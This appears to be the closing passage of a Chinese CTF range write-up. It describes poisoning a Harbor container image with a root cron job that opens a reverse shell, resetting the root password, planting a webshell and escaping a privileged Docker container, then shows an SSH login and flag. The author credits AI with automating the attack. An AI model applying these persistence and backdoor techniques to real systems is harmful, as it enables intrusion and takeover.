![Pasted image 20261209122652.png](https://cdn.jsdelivr.net/gh/faabbi/faabbi.github.io@59b6c3eae02c1e67234df7545fdfb67071b62a7f/images/cloudnet/Pasted%20image%2020261209122652.png)

45这台机器上有个p.php，这里可以合理猜测45这台机器上的web服务就是harbor的system镜像，然后把镜像注入恶意程序，我写了个定时任务root弹shell，改root密码，以及落地webshell，进去之后是个特权docker，逃逸就没必要说了，这个如果还不会就没必要来打仿真场景了

ssh上去拿flag即可
```bash
[root@master ~]# ssh -i id_ed25519 root@172.22.50.45
Welcome to Ubuntu 20.04.6 LTS (GNU/Linux 5.4.0-189-generic x86_64)

 * Documentation:  https://help.ubuntu.com
 * Management:     https://landscape.canonical.com
 * Support:        https://ubuntu.com/pro
Failed to connect to https://changelogs.ubuntu.com/meta-release-lts. Check your Internet connection or proxy settings


Welcome to Alibaba Cloud Elastic Compute Service !

Last login: Wed Dec  9 12:30:12 2026 from 172.22.15.75
root@iZ8vbhzykgdcxhcnvy5x3bZ:~# cat /flag.txt
flag{76c82458-af10-4a87-8ebc-5f3b406cc9af}
```

打完我只想说，ai改变生活，减少了很多手操的地方，不需要像以前一样一直手动试了，发布号令等着吃就行了
